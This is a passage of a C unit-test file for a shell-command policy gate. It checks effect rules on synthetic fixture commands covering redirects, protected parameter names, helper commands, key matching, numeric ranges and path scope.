      "assemble_capture -- a b >one >two & assemble_capture -- c d &>three &";
  const char overwritten[] = "assemble_capture -- a b >shared >last & "
                             "assemble_capture -- c d >>./shared &";
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  CHECK(sg_gate_set_effect_rules(gate, &captured, 1) == SG_OK);
  check_with_limits(gate, separate, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  sg_effect_result_t pair = check_with_limits(
      gate, overwritten, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4887);
  CHECK(pair.first_owner != pair.second_owner &&
        graph.nodes[pair.first_owner].cmd.backgrounded &&
        graph.nodes[pair.second_owner].cmd.backgrounded);
  check_with_limits(gate,
                    "assemble_capture -- a b >shared & "
                    "assemble_capture -- c ./shared &",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4887);
  check_with_limits(gate,
                    "assemble_capture -- a b >./a & assemble_capture -- c d &",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble_capture -- a b <shared & "
                    "assemble_capture -- c d >shared &",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble_capture -- a b <>shared & "
                    "assemble_capture -- c d >shared &",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4887);
  check_with_limits(gate,
                    "assemble_capture -- a b >\"$destination\" & "
                    "assemble_capture -- c d >elsewhere &",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4887);
  check_with_limits(gate,
                    "assemble_capture -- a b >one 2>&1 & "
                    "assemble_capture -- c d >two &",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4887);
  check_with_limits(gate, "assemble_capture -- a b >\"$destination\" &",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  CHECK(shell_dep_graph_parse(separate, sizeof separate - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t borrowed;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_OK);
  CHECK(borrowed.status == SG_EFFECT_UNKNOWN && borrowed.rule_id == 4887);
  CHECK(sg_gate_set_effect_rules(gate, &legacy, 1) == SG_OK);
  check_with_limits(gate, overwritten, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t both[] = {legacy, captured};
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check_with_limits(gate, overwritten, &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4887);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4887);
  sg_gate_free(gate);
  st_policy_free(shape);
}

static void test_protected_argv_parameter(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("record_fixture --label *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "record_fixture --other *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *shape = command_policy("record_fixture --label *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("record_fixture"),
      .argument = 2,
  };
  char protected[] = "PRIVATE_LABEL";
  sg_effect_rule_t strict = {
      .id = 4849,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_NO_PROTECTED_PARAMETER,
                .protected_parameter = protected,
                .protected_parameter_length = sizeof(protected) - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  const char direct[] = "record_fixture --label \"$PRIVATE_LABEL\"";
  const char braced[] = "record_fixture --label \"${PRIVATE_LABEL}\"";
  const char alternate[] = "record_fixture --label \"$OTHER_LABEL\"";
  const char composite[] = "record_fixture --label \"x$PRIVATE_LABEL\"";
  const char literal[] = "record_fixture --label 'fixture'";
  const char mention[] = "record_fixture --label '$PRIVATE_LABEL'";
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  check(gate, direct, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4849);
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_origin_fixture, NULL) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  protected[0] = 'X'; /* Installation owns the spelling. */
  check_source_fields(gate, direct, buffer, bytes, SG_EFFECT_MATCH, 4849);
  check_source_fields(gate, braced, buffer, bytes, SG_EFFECT_MATCH, 4849);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4849);
  check_source_fields(gate, literal, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, mention, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, alternate, buffer, bytes, SG_EFFECT_UNKNOWN, 4849);
  check_source_fields(gate, composite, buffer, bytes, SG_EFFECT_MATCH, 4849);
  check_source_fields(gate, "record_fixture --label $PRIVATE_LABEL", buffer,
                      bytes, SG_EFFECT_UNKNOWN, 4849);
  check(gate, "false && record_fixture --label \"$PRIVATE_LABEL\"",
        SG_EFFECT_NO_MATCH, 0, 0);
  check_source_fields(gate, "record_fixture --other \"$PRIVATE_LABEL\"", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);

  protected[0] = 'P';
  sg_effect_rule_t proof = strict;
  proof.action = SG_EFFECT_DENY_IF;
  proof.id = 4850;
  CHECK(sg_gate_set_effect_rules(gate, &proof, 1) == SG_OK);
  check_source_fields(gate, direct, buffer, bytes, SG_EFFECT_MATCH, 4850);
  check_source_fields(gate, alternate, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, composite, buffer, bytes, SG_EFFECT_MATCH, 4850);

  sg_effect_rule_t rows[] = {proof, proof};
  rows[0].id = 4851;
  rows[0].outcome = SG_VERDICT_DENY_ESCALATE;
  rows[0].first.protected_parameter = "OTHER_LABEL";
  rows[0].first.protected_parameter_length = sizeof("OTHER_LABEL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check_source_fields(gate, direct, buffer, bytes, SG_EFFECT_MATCH, 4850);
  CHECK(sg_gate_evaluate(gate, alternate, strlen(alternate), buffer, bytes,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_MATCH);
  CHECK(result.effect.verdict == SG_VERDICT_DENY_ESCALATE);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4851);

  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  check_source_fields(gate,
                      "record_fixture --label literal\"$PRIVATE_LABEL\"tail",
                      buffer, bytes, SG_EFFECT_MATCH, 4849);
  check_source_fields(
      gate, "false && record_fixture --label literal\"$PRIVATE_LABEL\"tail",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "record_fixture --label \"$PRIVATE_LABEL\"*",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4849);
  check_source_fields(gate, "record_fixture --label \"$PRIVATE_LABEL\"$TAIL",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4849);
  check_source_fields(
      gate, "record_fixture --label \"$A$B$C$D$E$F$G$H${PRIVATE_LABEL}\"",
      buffer, bytes, SG_EFFECT_MATCH, 4849);
  st_policy_t *two_operands = command_policy("record_fixture --pair * *");
  sg_effect_operand_model_t first_field = model, second_field = model;
  first_field.shape_policy = second_field.shape_policy = two_operands;
  second_field.argument = 3;
  sg_effect_rule_t two_rules[] = {proof, proof};
  two_rules[0].id = 60600;
  two_rules[0].first.owner_policy = two_operands;
  two_rules[0].first.operand_model = &first_field;
  two_rules[1] = two_rules[0];
  two_rules[1].id = 60601;
  two_rules[1].first.operand_model = &second_field;
  CHECK(sg_gate_set_effect_rules(gate, two_rules, 2) == SG_OK);
  check_source_fields(
      gate, "record_fixture --pair \"$OTHER_LABEL\" \"$PRIVATE_LABEL\"", buffer,
      bytes, SG_EFFECT_MATCH, 60601);
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  st_policy_free(two_operands);
  enum { many_count = 5000 };
  sg_effect_rule_t *many = malloc(many_count * sizeof(*many));
  CHECK(many);
  static const char *const other_names[] = {"UNRELATED_A", "UNRELATED_B",
                                            "UNRELATED_C"};
  for (size_t j = 0; j < many_count; ++j) {
    many[j] = proof;
    many[j].id = 63000u + j;
    many[j].first.protected_parameter = other_names[j % 3u];
    many[j].first.protected_parameter_length =
        strlen(many[j].first.protected_parameter);
  }
  many[many_count - 1].first.protected_parameter = "PRIVATE_LABEL";
  many[many_count - 1].first.protected_parameter_length =
      sizeof("PRIVATE_LABEL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, many_count) == SG_OK);
  free(many);
  check_source_fields(gate,
                      "record_fixture --label literal\"$PRIVATE_LABEL\"tail",
                      buffer, bytes, SG_EFFECT_MATCH, 63000u + many_count - 1u);
  CHECK(sg_gate_set_effect_rules(gate, &proof, 1) == SG_OK);
  strict.first.protected_parameter = "9INVALID";
  strict.first.protected_parameter_length = sizeof("9INVALID") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_ERR_INVALID);
  check_source_fields(gate, direct, buffer, bytes, SG_EFFECT_MATCH, 4850);
  strict.first.protected_parameter = protected;
  strict.first.protected_parameter_length = sizeof(protected) - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  CHECK(shell_dep_graph_parse(direct, sizeof(direct) - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN && retained.rule_id == 4849);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(commands);
}

static void test_declared_helper_argv_tail(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("launch_fixture * * *");
  add_command_pattern(commands, "launch_fixture * * * *");
  add_command_pattern(commands, "other_fixture * * *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("launch_fixture * * *");
  add_command_pattern(owner, "launch_fixture * * * *");
  st_policy_t *shape = command_policy("launch_fixture --check * *");
  add_command_pattern(shape, "launch_fixture --check token * *");
  st_policy_t *helper = command_policy("read_fixture report");
  st_policy_t *other = command_policy("read_fixture summary");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("launch_fixture"),
      .argument = 1,
      .from_end = true,
  };
  sg_effect_rule_t rule = {
      .id = 4858,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARGV_TAIL,
                .owner_policy = owner,
                .peer_policy = helper,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "launch_fixture --check read_fixture report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "launch_fixture --check token read_fixture report >receipt",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "launch_fixture --check other_fixture report", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4858);
  check(gate, "launch_fixture --check read_fixture summary", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4858);
  check(gate, "launch_fixture --check read_fixture 'report summary'",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4858);
  check(gate, "launch_fixture --other read_fixture report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4858);
  check(gate, "launch_fixture --check '' report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4858);
  check(gate, "launch_fixture --check \"$unknown\" report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4858);
  check(gate, "other_fixture --check read_fixture report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "false && launch_fixture --check other_fixture report",
        SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t rows[] = {rule, rule};
  rows[1].id = 4859;
  rows[1].first.peer_policy = other;
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check(gate, "launch_fixture --check read_fixture report", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4859);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4859);
  sg_effect_rule_t invalid = rule;
  invalid.first.peer_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);

  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  field_resolution_t fields = {.argv = "7:--check,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char shifted[] = "launch_fixture $fields read_fixture report";
  check_source_fields(gate, shifted, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "7:--check,5:token,";
  check_source_fields(gate, shifted, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "launch_fixture $fields read_fixture summary",
                      buffer, bytes, SG_EFFECT_MATCH, 4858);
  fields.argv = "7:--other,";
  check_source_fields(gate, shifted, buffer, bytes, SG_EFFECT_UNKNOWN, 4858);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(other);
  st_policy_free(helper);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_declared_helper_output_scope(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("delegate_fixture * * * *");
  add_command_pattern(owner, "delegate_fixture * * * * *");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *outer = command_policy("delegate_fixture --run * --emit *");
  add_command_pattern(outer, "delegate_fixture --run * --emit * *");
  st_policy_t *helper = command_policy("publish_fixture --emit *");
  add_command_pattern(helper, "publish_fixture --emit * *");
  /* Only the declared publishing helper in the outer grammar gives the
   * final operands the output role. The shell's own redirects are separate. */
  st_policy_t *outputs =
      command_policy("delegate_fixture --run publish_fixture --emit *");
  add_command_pattern(outputs,
                      "delegate_fixture --run publish_fixture --emit * *");
  sg_effect_operand_model_t helper_model = {
      .shape_policy = outer,
      .command = OPERAND_TEXT("delegate_fixture"),
      .argument = 2,
  };
  sg_effect_operand_model_t output_model = helper_model;
  output_model.shape_policy = outputs;
  output_model.argument = 4;
  sg_effect_rule_t rules[] = {
      {.id = 4889,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_ARGV_TAIL,
                 .owner_policy = owner,
                 .peer_policy = helper,
                 .operand_model = &helper_model}},
      {.id = 4890,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_PATH_TAIL_IN_TREE,
                 .path = "/project/stage",
                 .path_length = sizeof("/project/stage") - 1u,
                 .owner_policy = owner,
                 .operand_model = &output_model}},
      {.id = 4891,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_DENY_IF,
       .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                 .path = "/project/caller.log",
                 .path_length = sizeof("/project/caller.log") - 1u,
                 .owner_policy = owner}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "delegate_fixture --run publish_fixture --emit stage/a stage/b",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "delegate_fixture --run other_fixture --emit stage/a",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4889);
  check(gate,
        "delegate_fixture --run publish_fixture --emit stage/a stage-other/b",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4890);
  check(gate, "delegate_fixture --other publish_fixture --emit stage/a",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4889);
  check(gate, "delegate_fixture --run publish_fixture --emit ''",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4890);
  check(gate, "delegate_fixture --run publish_fixture --emit stage/../live",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4890);

  const char caller_redirect[] =
      "delegate_fixture --run publish_fixture --emit stage/a >caller.log";
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  check_with_limits(gate, caller_redirect, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  sg_effect_result_t caller = check_with_limits(
      gate, caller_redirect, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4891);
  CHECK(caller.first_edge < graph.edge_count);
  CHECK(graph.edges[caller.first_edge].type == SHELL_EDGE_FD_OPEN &&
        graph.edges[caller.first_edge].from == caller.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4891);

  field_resolution_t fields = {.argv = "8:stage/ok,8:stage/id,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] =
      "delegate_fixture --run publish_fixture --emit $fields";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW && fields.calls == 1);
  fields.argv = "8:stage/ok,11:outside/bad,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4890);
  CHECK(fields.calls == 2);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(outputs);
  st_policy_free(helper);
  st_policy_free(outer);
  st_policy_free(owner);
}

static void test_declared_lock_update_key(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("guard_fixture * * *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("guard_fixture * * *");
  st_policy_t *shape = command_policy("guard_fixture * * *");
  st_policy_t *updater = command_policy("update_fixture *");
  sg_effect_operand_model_t lock = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("guard_fixture"),
      .argument = 1,
      .operand_prefix = OPERAND_TEXT("--lock="),
  };
  sg_effect_operand_model_t update = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("guard_fixture"),
      .from_end = true,
      .operand_prefix = OPERAND_TEXT("--key="),
  };
  sg_effect_operand_model_t helper = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("guard_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rows[] = {
      {.id = 4860,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_EQUAL_COMMAND_KEYS,
       .join = SG_EFFECT_JOIN_OPERANDS,
       .first = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = owner,
                 .operand_model = &lock},
       .second = {.kind = SG_EFFECT_COMMAND_KEY,
                  .owner_policy = owner,
                  .operand_model = &update}},
      {.id = 4861,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_ARGV_TAIL,
                 .owner_policy = owner,
                 .peer_policy = updater,
                 .operand_model = &helper}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check(gate,
        "guard_fixture --lock=alpha update_fixture --key=alpha; "
        "guard_fixture --lock=beta update_fixture --key=beta",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t pair =
      check(gate, "guard_fixture --lock=alpha update_fixture --key=beta",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 4860);
  CHECK(pair.first_owner == pair.second_owner && pair.first_edge == UINT32_MAX);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4860);
  check(gate, "guard_fixture --lock=a/./b update_fixture --key=a/b",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4860);
  check(gate, "guard_fixture --lock='a b' update_fixture '--key=a b' >receipt",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "guard_fixture --lock=alpha inspect_fixture --key=alpha",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4861);
  check(gate,
        "guard_fixture --lock=alpha update_fixture --key=", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4860);
  check(gate, "guard_fixture --lock=alpha update_fixture \"$target\"",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4860);
  check(gate, "false && guard_fixture --lock=alpha update_fixture --key=beta",
        SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rows[0];
  invalid.join |= SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rows[0];
  invalid.second.owner_policy = updater;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  update.argument = 2;
  update.operand_prefix = lock.operand_prefix;
  CHECK(sg_gate_set_effect_rules(gate, rows, 1) == SG_OK);
  check(gate, "guard_fixture --lock=alpha update_fixture --key=alpha",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4860);

  char ending[] = ".lock";
  lock.key_suffix = (sg_effect_operand_bytes_t){ending, sizeof ending - 1};
  lock.strip_key_suffix = true;
  update.argument = 0;
  update.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("--key=");
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  ending[0] = '_';
  check(gate, "guard_fixture --lock=alpha.lock update_fixture --key=alpha",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "guard_fixture --lock=alpha.lock.lock update_fixture --key=alpha",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4860);
  check(gate, "guard_fixture --lock=alpha_lock update_fixture --key=alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4860);
  check(gate, "guard_fixture --lock=.lock update_fixture --key=lock",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4860);
  check(gate, "guard_fixture --lock='a b.lock' inspect_fixture '--key=a b'",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4861);
  sg_gate_free(gate);
  st_policy_free(updater);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_declared_deadline_operand(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("deadline_fixture * *");
  add_command_pattern(owner, "deadline_fixture *");
  add_command_pattern(owner, "deadline_fixture * * *");
  st_policy_t *shape = command_policy("deadline_fixture --seconds * build");
  add_command_pattern(shape, "deadline_fixture * build");
  st_policy_t *commands = command_policy("other_fixture *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("deadline_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rules[] = {
      {.id = 4892,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_DECIMAL_IN_RANGE,
                 .minimum_decimal = 1,
                 .maximum_decimal = 30,
                 .owner_policy = owner,
                 .operand_model = &model}},
      {0},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  check(gate, "deadline_fixture --seconds 1 build", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "deadline_fixture --seconds 00030 build", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "deadline_fixture --seconds 0 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4892);
  check(gate, "deadline_fixture --seconds 31 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4892);
  check(gate, "deadline_fixture --seconds 9999999999999999999999 build",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4892);
  const char *unproved[] = {
      "deadline_fixture --seconds 9999999999999999999999x build",
      "deadline_fixture --seconds +1 build",
      "deadline_fixture --seconds -1 build",
      "deadline_fixture --seconds 1.5 build",
      "deadline_fixture --seconds 2s build",
      "deadline_fixture --seconds '' build",
      "deadline_fixture --seconds \"$operand\" build",
      "deadline_fixture --seconds",
      "deadline_fixture --other 1 build",
  };
  for (size_t i = 0; i < sizeof(unproved) / sizeof(*unproved); ++i)
    check(gate, unproved[i], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4892);
  check(gate, "other_fixture 100", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && deadline_fixture --seconds 31 build",
        SG_EFFECT_NO_MATCH, 0, 0);

  /* Adjacent rules share invocation facts, not a result for a different
   * interval. Reverse which end supplies the distinguishing bound. */
  rules[1] = rules[0];
  rules[1].id = 4893;
  rules[1].first.maximum_decimal = 29;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "deadline_fixture --seconds 30 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4893);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4893);
  rules[1].first.maximum_decimal = 30;
  rules[1].first.minimum_decimal = 2;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "deadline_fixture --seconds 1 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4893);
  rules[1].first.minimum_decimal = 31;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_ERR_INVALID);
  check(gate, "deadline_fixture --seconds 1 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4893);

  rules[0].first.maximum_decimal = SIZE_MAX;
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  char large[128];
  CHECK(snprintf(large, sizeof(large), "deadline_fixture --seconds %zu build",
                 SIZE_MAX) > 0);
  check(gate, large, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(snprintf(large, sizeof(large), "deadline_fixture --seconds %zu0 build",
                 SIZE_MAX) > 0);
  check(gate, large, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4892);
  rules[0].first.maximum_decimal = 30;

  model.argument = 1;
  model.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("--seconds=");
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  check(gate, "deadline_fixture --seconds=09 build", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "deadline_fixture --seconds=90 build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4892);
  check(gate, "deadline_fixture --other=9 build", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4892);

  field_resolution_t fields = {.argv = "12:--seconds=30,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate, "deadline_fixture $fields build", buffer, bytes,
                      SG_EFFECT_NO_MATCH, 0);
  fields.argv = "12:--seconds=31,";
  check_source_fields(gate, "deadline_fixture $fields build", buffer, bytes,
                      SG_EFFECT_MATCH, 4892);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_declared_last_verification_setting(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("transport_fixture * *");
  add_command_pattern(commands, "transport_fixture * * *");
  add_command_pattern(commands, "transport_fixture *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("transport_fixture * *");
  add_command_pattern(owner, "transport_fixture * * *");
  add_command_pattern(owner, "transport_fixture *");
  /* Only these synthetic invocation forms declare last-assignment-wins.
   * In particular, do not claim a setting for a config or terminator form. */
  st_policy_t *shape = command_policy("transport_fixture node --verify=on");
  add_command_pattern(shape, "transport_fixture node --verify=off");
  add_command_pattern(shape, "transport_fixture node --verify=off --verify=on");
  add_command_pattern(shape, "transport_fixture node --verify=on --verify=off");
